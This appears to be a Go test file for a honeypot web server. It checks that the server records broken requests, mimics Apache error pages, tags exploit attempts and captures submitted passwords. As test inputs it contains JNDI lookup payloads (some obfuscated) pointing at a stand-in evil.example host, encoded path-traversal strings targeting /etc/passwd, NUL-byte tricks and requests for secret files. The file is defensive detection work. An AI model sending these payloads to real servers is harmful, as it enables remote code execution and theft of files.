/*
©AngelaMos | 2026
server_test.go

Tests for the HTTP honeypot over real connections

The harness has no rate limit, so no test here sees the answer 429. sendRaw
sends the broken requests, because the client of net/http would refuse to.

Tests:
  Broken and unfinished requests are recorded as raw text, and valid ones once
  Errors and unusual requests are answered in the words of Apache
  Traps, path traversal, NUL bytes and JNDI lookups are exploits
  Form fields, Basic credentials and XML-RPC arguments are logins
  The detector finds a scan, a brute force and an exploit in the events
  Start waits for the last record, but no handler waits for a client that left

Connects to:
  server.go, middleware.go, connection.go, routes.go - the code under test
  errors.go, exploit.go, login.go, decode.go - under test as well
  service.go (testkit) - NewHarness() has everything the service needs
  detector.go - gets the events in TestWebEventsFeedTheDetector
*/

package httpd

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/CarterPerez-dev/hive/internal/config"
	"github.com/CarterPerez-dev/hive/internal/event"
	"github.com/CarterPerez-dev/hive/internal/mitre"
	"github.com/CarterPerez-dev/hive/internal/testkit"
	"github.com/CarterPerez-dev/hive/pkg/types"
)

const formType = "application/x-www-form-urlencoded"

type webServer struct {
	*testkit.Harness
	url    string
	client *http.Client
}

func startHTTP(
	t *testing.T, configure ...func(h *testkit.Harness),
) *webServer {
	t.Helper()

	h := testkit.NewHarness(t)
	h.Config.HTTP.Port = testkit.FreePort(t)
	for _, apply := range configure {
		apply(h)
	}
	h.Stop = testkit.Start(t, New(
		h.Config, h.Events, h.Logger, h.Tracker, h.Limiter,
	))
	addr := fmt.Sprintf("127.0.0.1:%d", h.Config.HTTP.Port)
	require.NoError(t, testkit.Dial(t, addr).Close())

	return &webServer{
		Harness: h,
		url:     "http://" + addr,
		client: &http.Client{
			Timeout: testkit.Timeout,
			CheckRedirect: func(*http.Request, []*http.Request) error {
				return http.ErrUseLastResponse
			},
		},
	}
}

func (s *webServer) request(
	t *testing.T, method, target, contentType, body string,
) *http.Request {
	t.Helper()

	req, err := http.NewRequestWithContext(
		t.Context(), method, s.url+target, strings.NewReader(body),
	)
	require.NoError(t, err)
	req.Header.Set("User-Agent", "Mozilla/5.0")
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	return req
}

func (s *webServer) send(t *testing.T, req *http.Request) int {
	t.Helper()

	resp, err := s.client.Do(req)
	require.NoError(t, err)
	_, err = io.Copy(io.Discard, resp.Body)
	require.NoError(t, err)
	require.NoError(t, resp.Body.Close())
	return resp.StatusCode
}

func (s *webServer) sendRaw(t *testing.T, request string) string {
	t.Helper()

	conn := testkit.Dial(t, strings.TrimPrefix(s.url, "http://"))
	_, err := io.WriteString(conn, request)
	require.NoError(t, err)
	reply, err := io.ReadAll(conn)
	require.NoError(t, err)
	return string(reply)
}

func (s *webServer) awaitIdle(t *testing.T) {
	t.Helper()

	require.Eventually(t, func() bool {
		return s.Tracker.Count() == 0
	}, testkit.Timeout, testkit.Tick)
}

func captured(t *testing.T, ev *types.Event) map[string]any {
	t.Helper()

	var data map[string]any
	require.NoError(t, json.Unmarshal(ev.ServiceData, &data))
	return data
}

func rpcCall(method string, args ...string) string {
	return "<methodName>" + method + "</methodName><params><param>" +
		"<value><string>" +
		strings.Join(args, "</string></value></param>\n<param>"+
			"<value><string>") +
		"</string></value></param></params>"
}

func rpcMulticall(calls ...[]string) string {
	var body strings.Builder
	body.WriteString("<methodName>system.multicall</methodName>" +
		"<params><param><value><array><data>")
	for _, call := range calls {
		body.WriteString("<value><struct><member><name>methodName" +
			"</name><value><string>" + call[0] +
			"</string></value></member><member><name>params</name>" +
			"<value><array><data>")
		for _, arg := range call[1:] {
			body.WriteString("<value>" + arg + "</value>")
		}
		body.WriteString(
			"</data></array></value></member></struct></value>\n",
		)
	}
	return body.String()
}

func TestHostHeaderIsCaptured(t *testing.T) {
	s := startHTTP(t)
	requests := s.Bus.Subscribe(1, config.TopicCommand)
	s.sendRaw(t, "GET / HTTP/1.1\r\nHost: shop.example\r\n"+
		"Connection: close\r\n\r\n")

	assert.Equal(t,
		"shop.example", captured(t, testkit.Next(t, requests))["host"],
	)
}

func TestRequestsTheParserRejectsAreRecorded(t *testing.T) {
	const valid = "POST / HTTP/1.1\r\nHost: a\r\nContent-Length: 2\r\n\r\nhi"

	for name, tt := range map[string]struct {
		before string
		broken string
	}{
		"lookup in the Host header": {
			"", "GET / HTTP/1.1\r\nHost: ${jndi:ldap://evil.example/a}\r\n\r\n",
		},
		"broken encoding": {
			"", "GET /cgi-bin/.%%32%65/ HTTP/1.1\r\nHost: a\r\n\r\n",
		},
		"unknown expectation": {
			"", "GET / HTTP/1.1\r\nHost: a\r\nExpect: x\r\n\r\n",
		},
		"another protocol":      {"", "\x16\x03\x01\x02\x00\x01\n"},
		"after a valid request": {valid, "GET / NONSENSE\r\n\r\n"},
	} {
		t.Run(name, func(t *testing.T) {
			s := startHTTP(t)
			requests := s.Bus.Subscribe(10, config.TopicCommand)
			conn := testkit.Dial(t, strings.TrimPrefix(s.url, "http://"))
			if tt.before != "" {
				_, err := io.WriteString(conn, tt.before)
				require.NoError(t, err)
				reply, err := http.ReadResponse(bufio.NewReader(conn), nil)
				require.NoError(t, err)
				require.NoError(t, reply.Body.Close())
				assert.Equal(t,
					"hi", captured(t, testkit.Next(t, requests))["body"],
				)
			}

			_, err := io.WriteString(conn, tt.broken)
			require.NoError(t, err)
			ev := testkit.Next(t, requests)
			assert.Equal(t, types.EventRequest, ev.EventType)
			assert.NotZero(t, ev.SourcePort)
			data := captured(t, ev)
			assert.Equal(t, true, data["malformed"])
			if tt.before == "" {
				assert.Equal(t, tt.broken, data["raw"])
			} else {
				assert.Contains(t,
					[]any{tt.broken, tt.broken[1:]}, data["raw"],
				)
			}
			s.awaitIdle(t)
			assert.Empty(t, requests)
		})
	}
}

func TestUnfinishedRequestIsRecorded(t *testing.T) {
	s := startHTTP(t)
	requests := s.Bus.Subscribe(10, config.TopicCommand)
	conn := testkit.Dial(t, strings.TrimPrefix(s.url, "http://"))
	_, err := io.WriteString(conn, "GET /admin HTTP/1.1\r\nHos")
	require.NoError(t, err)
	require.NoError(t, conn.Close())

	assert.Equal(t,
		"GET /admin HTTP/1.1\r\nHos",
		captured(t, testkit.Next(t, requests))["raw"],
	)
}

func TestLongBrokenRequestIsCutShort(t *testing.T) {
	s := startHTTP(t)
	requests := s.Bus.Subscribe(10, config.TopicCommand)
	s.sendRaw(t, "GET / HTTP/1.1\r\nHost: {}\r\nX: "+
		strings.Repeat("x", 2*maxRawCapture)+"\r\n\r\n")

	raw := captured(t, testkit.Next(t, requests))["raw"]
	assert.Len(t, raw, maxRawCapture)
}

func TestValidRequestsAreNotRecordedTwice(t *testing.T) {
	s := startHTTP(t)
	requests := s.Bus.Subscribe(100, config.TopicCommand)

	upload := strings.Repeat("x", 2*maxBodyCapture)
	for _, body := range []string{"", upload, "short", ""} {
		s.send(t, s.request(t, http.MethodPost, "/", "", body))
	}
	s.client.CloseIdleConnections()
	s.sendRaw(t,
		"OPTIONS * HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n",
	)

	for _, method := range []string{
		"POST", "POST", "POST", "POST", "OPTIONS",
	} {
		assert.Equal(t,
			method, captured(t, testkit.Next(t, requests))["method"],
		)
	}
	s.awaitIdle(t)
	assert.Empty(t, requests)
}

func TestErrorsLookLikeThoseOfApache(t *testing.T) {
	const rest = " HTTP/1.1\r\nHost: shop.example:8055\r\n" +
		"Connection: close\r\n\r\n"

	s := startHTTP(t)
	for request, want := range map[string][]string{
		"GET / HTTP/1.1\r\nHost: {}\r\n\r\n": {
			"HTTP/1.1 400 Bad Request\r\n",
			"<title>400 Bad Request</title>",
			"<p>Your browser sent a request that this server " +
				"could not understand.",
			"Server at ubuntu-server Port 80</address>",
		},
		"GET /nope" + rest: {
			"HTTP/1.1 404 Not Found\r\n",
			"<h1>Not Found</h1>",
			"<p>The requested URL was not found on this server.</p>",
			"Server at shop.example Port 8055</address>",
		},
		"GET /.env" + rest: {
			"HTTP/1.1 403 Forbidden\r\n",
			"<h1>Forbidden</h1>",
			"<p>You don't have permission to access this resource.</p>",
			"Server at shop.example Port 8055</address>",
		},
	} {
		reply := s.sendRaw(t, request)
		for _, text := range append(want,
			"\r\nServer: "+config.HTTPServer+"\r\n",
			"\r\nContent-Type: text/html; charset=iso-8859-1\r\n",
			"\r\nDate: ",
			"<address>"+config.HTTPServer+" Server at ",
		) {
			assert.Contains(t, reply, text)
		}
	}
}

func TestUnusualRequestsAreAnsweredLikeApache(t *testing.T) {
	const (
		notFound = "HTTP/1.1 404 Not Found\r\n"
		found    = "HTTP/1.1 302 Found\r\n"
		allowed  = "\r\nAllow: GET,POST,OPTIONS,HEAD\r\n"
		noBody   = "\r\nContent-Length: 0\r\n"
	)

	s := startHTTP(t)
	for request, want := range map[string][]string{
		"CONNECT evil.example:443": {
			"HTTP/1.1 405 Method Not Allowed\r\n", allowed,
			"<h1>Method Not Allowed</h1>",
			"<p>The requested method CONNECT is not allowed for this URL.",
		},
		"TRACE /": {"HTTP/1.1 405 Method Not Allowed\r\n"},
		"OPTIONS *": {
			"HTTP/1.1 200 OK\r\n", allowed, noBody,
		},
		"GET /../../etc/passwd": {notFound, "<h1>Not Found</h1>"},
		"GET //wp-login.php":    {"HTTP/1.1 200 OK\r\n", "wp-submit"},
		"GET /phpmyadmin":       {"HTTP/1.1 200 OK\r\n", "pma_username"},
		"GET /wp-admin": {
			found, "\r\nLocation: /wp-login.php?", noBody,
		},
		"POST /wp-login.php": {
			found, "\r\nLocation: /wp-admin/\r\n", noBody,
		},
	} {
		reply := s.sendRaw(t, request+" HTTP/1.1\r\n"+
			"Host: shop.example\r\nConnection: close\r\n\r\n")
		for _, text := range want {
			assert.Contains(t, reply, text, request)
		}
	}
}

func TestExploitsAreReportedWithTheirTags(t *testing.T) {
	const (
		traversal = "path-traversal"
		nullByte  = "null-byte"
		lookup    = "jndi-lookup"
		sensitive = "sensitive-path"
	)

	for name, tt := range map[string]struct {
		target string
		header string
		body   string
		tags   []string
	}{
		"secrets":            {target: "/.env", tags: []string{sensitive}},
		"repository":         {target: "/.git/config", tags: []string{sensitive}},
		"backup":             {target: "/wp-config.php.bak", tags: []string{sensitive}},
		"traversal":          {target: "/../../etc/passwd", tags: []string{traversal}},
		"encoded slashes":    {target: "/..%2f..%2fetc/passwd", tags: []string{traversal}},
		"encoded dots":       {target: "/cgi-bin/.%2e/%2E%2e/bin/sh", tags: []string{traversal}},
		"encoded twice":      {target: "/a?f=..%252f..%252fetc", tags: []string{traversal}},
		"encoded thrice":     {target: "/a?f=%25252e%25252e%25252fetc", tags: []string{traversal}},
		"encoded digits":     {target: "/a?f=%%32%65%%32%65/etc", tags: []string{traversal}},
		"backslashes":        {target: `/a?f=..\..\boot.ini`, tags: []string{traversal}},
		"encoded backslash":  {target: "/a?f=..%5c..%5Cboot.ini", tags: []string{traversal}},
		"path parameter":     {target: "/a/..;/manager/html", tags: []string{traversal}},
		"traversal and NUL":  {target: "/a?f=../x%00.jpg", tags: []string{traversal, nullByte}},
		"NUL encoded twice":  {target: "/a?f=x%2500.jpg", tags: []string{nullByte}},
		"lookup in query":    {target: "/?x=${jndi:ldap://evil.example/a}", tags: []string{lookup}},
		"encoded lookup":     {target: "/?x=%24%7Bjndi:ldap://evil.example/a%7D", tags: []string{lookup}},
		"encoded letters":    {target: "/?x=%24%7b%6a%6e%64%69%3aldap%3a%2f%2fevil.example%2fa%7d", tags: []string{lookup}},
		"lookup in header":   {target: "/", header: "${JNDI:dns://evil.example}", tags: []string{lookup}},
		"disguised lookup":   {target: "/", header: "${${lower:j}ndi:ldap://evil.example}", tags: []string{lookup}},
		"lookup in form":     {target: "/", body: "user=${j${lower:n}di:rmi://evil.example}", tags: []string{lookup}},
		"traversal in form":  {target: "/", body: "file=../../etc/passwd", tags: []string{traversal}},
		"home page":          {target: "/"},
		"login page":         {target: "/wp-login.php"},
		"dots in a name":     {target: "/jquery-3.6.0.min.js?v=1..2"},
		"binary upload":      {target: "/", body: "\x7fELF\x02\x01\x00\x00"},
		"template in a form": {target: "/", body: "text=${name}, 100%25"},
	} {
		t.Run(name, func(t *testing.T) {
			s := startHTTP(t)
			exploits := s.Bus.Subscribe(10, config.TopicExploit)
			s.sendRaw(t, fmt.Sprintf(
				"POST %s HTTP/1.1\r\nHost: a\r\nX-Api-Version: %s\r\n"+
					"Content-Length: %d\r\nConnection: close\r\n\r\n%s",
				tt.target, tt.header, len(tt.body), tt.body,
			))
			s.awaitIdle(t)

			if tt.tags == nil {
				assert.Empty(t, exploits)
				return
			}
			require.Len(t, exploits, 1)
			ev := <-exploits
			assert.Equal(t, types.EventExploit, ev.EventType)
			assert.ElementsMatch(t,
				append(tt.tags, "mitre:T1190"), ev.Tags,
			)
			assert.Equal(t, map[string]any{
				"method": "POST", "target": tt.target,
			}, captured(t, ev))
		})
	}
}

func TestExploitInABrokenRequestIsReported(t *testing.T) {
	for request, tag := range map[string]string{
		"GET / HTTP/1.1\r\nHost: ${jndi:ldap://evil.example/a}\r\n\r\n": "jndi-lookup",
		"GET /cgi-bin/%%32%65%%32%65/%%32%65%%32%65/etc/passwd HTTP/1.1\r\n" +
			"Host: a\r\n\r\n": "path-traversal",
	} {
		t.Run(tag, func(t *testing.T) {
			s := startHTTP(t)
			exploits := s.Bus.Subscribe(10, config.TopicExploit)
			s.sendRaw(t, request)

			ev := testkit.Next(t, exploits)
			assert.Equal(t, []string{tag, "mitre:T1190"}, ev.Tags)
			assert.Equal(t, request, captured(t, ev)["raw"])
		})
	}
}

func TestStopWaitsUntilEveryRequestIsRecorded(t *testing.T) {
	s := startHTTP(t)
	recording, release := make(chan struct{}), make(chan struct{})
	s.Tracker.SetOnEnd(func(*types.Session) {
		close(recording)
		<-release
	})
	conn := testkit.Dial(t, strings.TrimPrefix(s.url, "http://"))
	_, err := io.WriteString(conn, "GET / HTTP/1.1\r\nHost: a\r\n\r\n")
	require.NoError(t, err)
	<-recording

	stopped := make(chan struct{})
	go func() {
		s.Stop()
		close(stopped)
	}()
	select {
	case <-stopped:
		t.Error("the service stopped while a request was recorded")
	case <-time.After(15 * testkit.Tick):
	}
	close(release)
	<-stopped
}

func TestSubmittedPasswordsAreLogins(t *testing.T) {
	const xmlHeader = `<?xml version="1.0" encoding="iso-8859-1"?>`

	tests := []struct {
		name        string
		method      string
		target      string
		contentType string
		body        string
		status      int
		want        []string
	}{
		{
			"WordPress form", http.MethodPost, "/wp-login.php",
			formType, "log=admin&pwd=wp%20secret", http.StatusFound,
			[]string{"login.success form admin:wp secret"},
		},
		{
			"WordPress form without a password",
			http.MethodPost, "/wp-login.php",
			formType, "log=admin&pwd=", http.StatusFound,
			[]string{"login.success form admin:"},
		},
		{
			"password with a percent sign", http.MethodPost, "/wp-login.php",
			formType, "log=admin&pwd=100%", http.StatusFound,
			[]string{"login.success form admin:100%"},
		},
		{
			"password with a semicolon", http.MethodPost, "/wp-login.php",
			formType, "log=admin&pwd=ab;cd", http.StatusFound,
			[]string{"login.success form admin:ab;cd"},
		},
		{
			"password that is encoded only in part",
			http.MethodPost, "/wp-login.php",
			formType, "log=admin&pwd=p%zz+%26%2", http.StatusFound,
			[]string{"login.success form admin:p%zz &%2"},
		},
		{
			"form in parts", http.MethodPost, "/wp-login.php?log=other&%",
			"multipart/form-data; boundary=x",
			"--x\r\nContent-Disposition: form-data; name=\"log\"\r\n\r\n" +
				"admin\r\n--x\r\n" +
				"Content-Disposition: form-data; name=\"pwd\"\r\n\r\n" +
				"100%;+\r\n--x--\r\n",
			http.StatusFound,
			[]string{"login.success form admin:100%;+"},
		},
		{
			"phpMyAdmin form",
			http.MethodPost, "/phpmyadmin/index.php",
			formType, "pma_username=root&pma_password=pma",
			http.StatusForbidden,
			[]string{"login.failed form root:pma"},
		},
		{
			"phpMyAdmin query", http.MethodGet,
			"/phpMyAdmin/index.php?pma_username=root&pma_password=x%",
			"", "", http.StatusOK,
			[]string{"login.failed form root:x%"},
		},
		{
			"XML-RPC call", http.MethodPost, "/xmlrpc.php", "text/xml",
			xmlHeader + "<methodCall>" +
				rpcCall("wp.getUsersBlogs", "admin", "p&amp;w") +
				"</methodCall>",
			http.StatusOK,
			[]string{"login.failed xmlrpc admin:p&w"},
		},
		{
			"XML-RPC call with a blog ID",
			http.MethodPost, "/xmlrpc.php", "text/xml",
			"<methodCall>" + rpcCall("wp.getAuthors", "1", "ed", "") +
				"</methodCall>",
			http.StatusOK,
			[]string{"login.failed xmlrpc ed:"},
		},
		{
			"many XML-RPC calls in a request that was cut short",
			http.MethodPost, "/xmlrpc.php", "text/xml",
			"<methodCall>" + rpcMulticall(
				[]string{"wp.getUsersBlogs", "admin", "one"},
				[]string{"demo.sayHello", "x", "y"},
				[]string{"wp.getUsersBlogs", "admin", "two"},
			),
			http.StatusOK,
			[]string{
				"login.failed xmlrpc admin:one",
				"login.failed xmlrpc admin:two",
			},
		},
		{
			"XML-RPC call without a login",
			http.MethodPost, "/xmlrpc.php", "text/xml",
			"<methodCall>" + rpcCall("pingback.ping", "http://a", "b") +
				"</methodCall>",
			http.StatusOK, nil,
		},
		{
			"login page", http.MethodGet, "/wp-login.php",
			"", "", http.StatusOK, nil,
		},
		{
			"form fields on another page", http.MethodPost, "/search",
			formType, "log=admin&pwd=x", http.StatusNotFound, nil,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := startHTTP(t)
			auth := s.Bus.Subscribe(10, config.TopicAuth)
			requests := s.Bus.Subscribe(1, config.TopicCommand)
			ended := make(chan *types.Session, 1)
			s.Tracker.SetOnEnd(func(sess *types.Session) { ended <- sess })

			assert.Equal(t, tt.status, s.send(t, s.request(
				t, tt.method, tt.target, tt.contentType, tt.body,
			)))
			sess := <-ended
			assert.Equal(t,
				sess.ID, testkit.Next(t, requests).SessionID,
			)

			assert.Equal(t, tt.want, loginsOf(t, auth))
			assert.Equal(t,
				len(tt.want) > 0 &&
					strings.HasPrefix(tt.want[0], "login.success"),
				sess.LoginSuccess,
			)
		})
	}
}

func loginsOf(t *testing.T, auth <-chan *types.Event) []string {
	t.Helper()

	var logins []string
	for len(auth) > 0 {
		ev := <-auth
		var data map[string]string
		require.NoError(t, json.Unmarshal(ev.ServiceData, &data))
		assert.NotEmpty(t, data["path"])
		assert.NotZero(t, ev.SourcePort)
		logins = append(logins, fmt.Sprintf("%s %s %s:%s",
			ev.EventType, data["auth_method"],
			data["username"], data["password"],
		))
	}
	return logins
}

func TestBasicCredentialsAreLoginsOnAnyPage(t *testing.T) {
	for target, want := range map[string]string{
		"/":     "login.success basic admin:s:cret",
		"/.env": "login.failed basic admin:s:cret",
	} {
		t.Run(target, func(t *testing.T) {
			s := startHTTP(t)
			auth := s.Bus.Subscribe(1, config.TopicAuth)
			req := s.request(t, http.MethodGet, target, "", "")
			req.SetBasicAuth("admin", "s:cret")
			s.send(t, req)

			s.awaitIdle(t)
			assert.Equal(t, []string{want}, loginsOf(t, auth))
		})
	}
}

func TestWebEventsFeedTheDetector(t *testing.T) {
	s := startHTTP(t)
	captured := s.Bus.Subscribe(100, config.TopicAll)
	detector := mitre.NewDetector()
	var found []string
	detect := func(ev *types.Event) {
		for _, detection := range detector.Detect(ev) {
			found = append(found, detection.TechniqueID)
		}
	}

	for _, service := range []types.ServiceType{
		types.ServiceSSH, types.ServiceFTP,
	} {
		detect(event.New(&types.Session{
			ServiceType: service, SourceIP: "127.0.0.1",
		}, types.EventConnect, nil))
	}
	require.NotContains(t, found, "T1046")
	for i := range 5 {
		s.send(t, s.request(
			t, http.MethodPost, "/wp-login.php", formType,
			url.Values{
				"log": {"admin"}, "pwd": {fmt.Sprint(i)},
			}.Encode(),
		))
	}
	drain := func() {
		s.awaitIdle(t)
		for len(captured) > 0 {
			detect(<-captured)
		}
	}
	drain()

	assert.Contains(t, found, "T1046", "the third service in a minute")
	assert.Contains(t, found, "T1110", "five passwords in a minute")
	assert.NotContains(t, found, "T1059.004")
	assert.NotContains(t, found, "T1190")

	s.send(t, s.request(t, http.MethodGet, "/.env", "", ""))
	drain()
	assert.Contains(t, found, "T1190", "a request for a secret")
}

func TestPasswordListOfALostClientIsCutShort(t *testing.T) {
	const burst = 20
	s := startHTTP(t, func(h *testkit.Harness) {
		h.LimitEvents(t, time.Hour, burst)
	})
	auth := s.Bus.Subscribe(1000, config.TopicAuth)

	calls := make([][]string, 200)
	for i := range calls {
		calls[i] = []string{"wp.getUsersBlogs", "admin", fmt.Sprint(i)}
	}
	conn := testkit.Dial(t, strings.TrimPrefix(s.url, "http://"))
	body := rpcMulticall(calls...)
	_, err := fmt.Fprintf(conn,
		"POST /xmlrpc.php HTTP/1.1\r\nHost: a\r\nContent-Length: %d"+
			"\r\n\r\n%s", len(body), body,
	)
	require.NoError(t, err)
	testkit.Next(t, auth)
	require.NoError(t, conn.Close())

	require.Eventually(t, func() bool {
		return s.Tracker.Count() == 0
	}, testkit.Timeout, testkit.Tick, "the handler waits for nobody")
	assert.LessOrEqual(t, len(auth), burst)
}
